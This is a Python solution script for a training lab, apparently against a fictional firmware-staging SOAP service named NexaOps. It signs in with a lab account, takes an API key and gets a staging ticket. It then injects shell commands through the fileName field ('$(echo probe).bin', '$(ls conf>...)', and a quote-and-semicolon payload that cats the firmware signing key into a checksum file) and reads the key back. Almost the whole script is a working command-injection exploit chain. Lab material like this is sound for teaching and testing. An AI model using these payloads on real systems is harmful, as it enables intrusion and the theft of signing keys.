#!/usr/bin/env python3
"""Lab 51 solution: a firmware image staged under its own name (a file name through dash, read back as a checksum).

Signs in as marcus.chen and copies the API key from My account, then:
  1. reads the FirmwareStaging WSDL: a second port, FirmwareAdminPort, offers StageFirmware;
  2. StageFirmware without a ticket names the Automation API route that issues one; REST issues the ticket;
  3. stages an image normally and reads its checksum file: the line ends with the file name the client gave;
  4. stages an image named $(echo probe).bin: a checksum file probe.bin appears, so the name went through a shell;
  5. lists conf/ into a checksum file and reads it, then stages a name that copies the signing key into one;
  6. GetFirmwareChecksum returns that file: the firmware signing key.
Standard library only.

    python3 solve.py [--url http://127.0.0.1:8480]
"""
import argparse
import base64
import html
import http.cookiejar
import json
import os
import re
import sys
import urllib.error
import urllib.parse
import urllib.request
from xml.sax.saxutils import escape

USER = "marcus.chen"
PASSWORD = os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026")
NS = "urn:nexaops:agent:firmware:v1"
WSSE = "http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"
IMAGE = base64.b64encode(b"NXFW\x01switch-core 7.4.2\n" + bytes(256)).decode()


def fail(message):
    print(f"[-] {message}")
    sys.exit(1)


class NexaOps:
    def __init__(self, url):
        self.url = url.rstrip("/")
        self.web = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.key = ""

    def sign_in(self, user, password):
        page = self.web.open(f"{self.url}/login", timeout=30).read().decode()
        token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
        form = urllib.parse.urlencode({"username": user, "password": password,
                                       "csrf_token": next(g for g in token.groups() if g)}).encode()
        self.web.open(f"{self.url}/login", form, timeout=30)
        account = self.web.open(f"{self.url}/account", timeout=30).read().decode()
        match = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
        if not match:
            fail(f"could not sign in as {user}")
        self.key = match.group(1)

    def get(self, path):
        with urllib.request.urlopen(f"{self.url}{path}", timeout=30) as response:
            return response.read().decode()

    def api(self, method, path, body=None):
        request = urllib.request.Request(f"{self.url}{path}", method=method,
                                         data=None if body is None else json.dumps(body).encode(),
                                         headers={"Authorization": f"Bearer {self.key}",
                                                  "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                return response.status, json.loads(response.read() or b"{}")
        except urllib.error.HTTPError as exc:
            return exc.code, json.loads(exc.read() or b"{}")

    def soap(self, operation, fields):
        """SOAP 1.1 FirmwareStaging call. Returns (fault string or None, {element: text}) of the reply."""
        body = "".join(f"<{name}>{escape(value)}</{name}>" for name, value in fields.items())
        envelope = (f'<s:Envelope xmlns:s="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="{NS}" '
                    f'xmlns:wsse="{WSSE}"><s:Header><wsse:Security><wsse:UsernameToken>'
                    f"<wsse:Username>{USER}</wsse:Username><wsse:Password>{escape(self.key)}</wsse:Password>"
                    f"</wsse:UsernameToken></wsse:Security></s:Header><s:Body><t:{operation}>{body}"
                    f"</t:{operation}></s:Body></s:Envelope>")
        request = urllib.request.Request(f"{self.url}/soap/FirmwareStaging", data=envelope.encode(),
                                         headers={"Content-Type": "text/xml; charset=utf-8",
                                                  "SOAPAction": f'"{NS}/{operation}"'})
        try:
            with urllib.request.urlopen(request, timeout=60) as response:
                text = response.read().decode()
        except urllib.error.HTTPError as exc:
            text = exc.read().decode()
        fault = re.search(r"<faultstring>(.*?)</faultstring>", text, re.S)
        values = {m.group(1): html.unescape(m.group(2)) for m in re.finditer(r"<(\w+)>([^<]*)</\1>", text)}
        return (html.unescape(fault.group(1)) if fault else None), values

    def stage(self, ticket, name):
        fault, reply = self.soap("StageFirmware", {"ticket": ticket, "fileName": name, "image": IMAGE})
        if fault:
            fail(f"StageFirmware({name!r}) was refused: {fault}")
        return reply

    def checksum(self, name):
        fault, reply = self.soap("GetFirmwareChecksum", {"fileName": name})
        return None if fault else reply.get("checksum", "")


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps base URL")
    args = parser.parse_args()

    nx = NexaOps(args.url)
    nx.sign_in(USER, PASSWORD)
    print(f"[+] signed in as {USER}, API key {nx.key[:13]}…")

    # 1. The way in: the WSDL's second port.
    wsdl = nx.get("/soap/FirmwareStaging?wsdl")
    if 'name="FirmwareAdminPort"' not in wsdl or "StageFirmware" not in wsdl:
        fail("the FirmwareStaging WSDL has no administration port")
    print("[+] FirmwareStaging WSDL: FirmwareAdminPort offers StageFirmware(ticket, fileName, image)")

    # 2. Without a ticket, the fault names the Automation API route that issues one.
    fault, _ = nx.soap("StageFirmware", {"ticket": "", "fileName": "probe.bin", "image": IMAGE})
    route = re.search(r"POST (/api/v2/\S+?)\)", fault or "")
    if not route:
        fail(f"StageFirmware without a ticket did not say where tickets come from: {fault}")
    print(f"[+] StageFirmware without a ticket: {fault}")
    status, issued = nx.api("POST", route.group(1), {"reason": "CHG-5120 core switch firmware 7.4.2"})
    if status != 201:
        fail(f"no firmware ticket: {status} {issued}")
    ticket = issued["ticket"]
    print(f"[+] REST {route.group(1)} -> ticket {ticket} (valid until {issued['expiresAt']})")

    # 3. A normal image: its checksum file ends with the file name we gave.
    nx.stage(ticket, "switch-core-7.4.2.bin")
    print(f"[+] staged switch-core-7.4.2.bin; checksum file: {(nx.checksum('switch-core-7.4.2.bin') or '').strip()}")

    # 4. Fingerprint: a command substitution in the name names the checksum file after its output.
    nx.stage(ticket, "$(echo probe).bin")
    probe = nx.checksum("probe.bin")
    if probe is None:
        fail("the file name does not go through a shell")
    print(f"[+] staged '$(echo probe).bin'; a checksum file probe.bin exists: {probe.strip()}")

    # 5. Use the checksum files as the output channel: list conf/, then copy the signing key into one.
    nx.stage(ticket, "$(ls conf>staging/ls.bin.sha256).bin")
    listing = (nx.checksum("ls.bin") or "").split()
    key_file = next((name for name in listing if name.endswith(".key")), "")
    if not key_file:
        fail(f"no key file in conf/: {listing}")
    print(f"[+] conf/ on fw-agent-01: {', '.join(listing)}")
    name = f'x";cat conf/{key_file}>staging/k.bin.sha256;#.bin'
    print(f"[+] StageFirmware fileName = {name}: {nx.stage(ticket, name).get('status')}")

    # 6. GetFirmwareChecksum returns the file the name wrote.
    key = (nx.checksum("k.bin") or "").strip()
    if not key.startswith("fsk-"):
        fail(f"k.bin's checksum file does not hold the key: {key!r}")
    print(f"[+] firmware signing key of fw-agent-01: {key}")


if __name__ == "__main__":
    main()
